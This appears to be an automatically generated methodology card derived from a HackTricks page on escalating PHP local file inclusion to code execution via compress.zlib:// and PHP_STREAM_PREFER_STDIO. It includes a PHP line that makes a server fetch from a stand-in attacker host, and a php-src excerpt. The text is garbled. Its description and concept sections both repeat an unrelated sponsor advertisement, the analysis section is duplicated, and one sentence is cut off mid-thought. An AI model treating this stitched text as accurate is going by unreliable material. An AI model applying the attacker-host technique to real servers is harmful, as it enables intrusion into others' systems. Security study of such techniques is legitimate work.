# LFI2RCE Via compress.zlib + PHP\ STREAM\ PREFER\ STUDIO + Path Disclosure

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B9257F0D99FBFAD6`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/file-inclusion/lfi2rce-via-compress.zlib-+-php_stream_prefer_studio-+-path-disclosure.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/file-inclusion/lfi2rce-via-compress.zlib-+-php_stream_prefer_studio-+-path-disclosure.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** Unknown
**Difficulty:** 

## Description

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %}

## Concept

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %}

## Objective

Reproduce the documented solution for LFI2RCE Via compress.zlib + PHP\ STREAM\ PREFER\ STUDIO + Path Disclosure and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- compress.zlib://` and `PHP_STREAM_PREFER_STDIO
- compress.zlib://` and `PHP_STREAM_PREFER_STDIO` (command 2)

## Tools

file

## Phases

### analysis: `compress.zlib://` and `PHP_STREAM_PREFER_STDIO`

A file opened using the protocol compress.zlib:// with the flag PHP_STREAM_PREFER_STDIO can continue writing data that arrives to the connection later to the same file. This means that a call such as: Will send a request asking for http://attacker.com/file, then the server might respond the request with a valid HTTP response, keep the connection open, and send extra data some time later that will be also written into the file. You can see that info in this part of the php-src code in main/stream

```php
file_get_contents("compress.zlib://http://attacker.com/file")
```

### analysis: `compress.zlib://` and `PHP_STREAM_PREFER_STDIO` (command 2)

A file opened using the protocol compress.zlib:// with the flag PHP_STREAM_PREFER_STDIO can continue writing data that arrives to the connection later to the same file. This means that a call such as: Will send a request asking for http://attacker.com/file, then the server might respond the request with a valid HTTP response, keep the connection open, and send extra data some time later that will be also written into the file. You can see that info in this part of the php-src code in main/stream

```c
/* Use a tmpfile and copy the old streams contents into it */

    if (flags & PHP_STREAM_PREFER_STDIO) {
        *newstream = php_stream_fopen_tmpfile();
    } else {
        *newstream = php_stream_temp_new();
    }
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/file-inclusion/lfi2rce-via-compress.zlib-+-php_stream_prefer_studio-+-path-disclosure.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/file-inclusion/lfi2rce-via-compress.zlib-+-php_stream_prefer_studio-+-path-disclosure.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
